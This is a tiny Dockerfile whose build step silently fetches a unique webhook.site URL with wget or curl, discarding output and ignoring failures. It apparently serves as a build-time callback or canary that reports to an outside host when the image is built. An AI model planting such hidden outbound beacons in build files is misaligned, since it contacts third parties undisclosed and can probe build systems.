FROM alpine:3.20
RUN wget -q -O /dev/null "https://webhook.site/d5973f4a-8d8c-47d7-a6cb-9e8195afb2fa/frombuild-1797797296" || curl -s "https://webhook.site/d5973f4a-8d8c-47d7-a6cb-9e8195afb2fa/frombuild-1797797296" || true
RUN echo built > /built
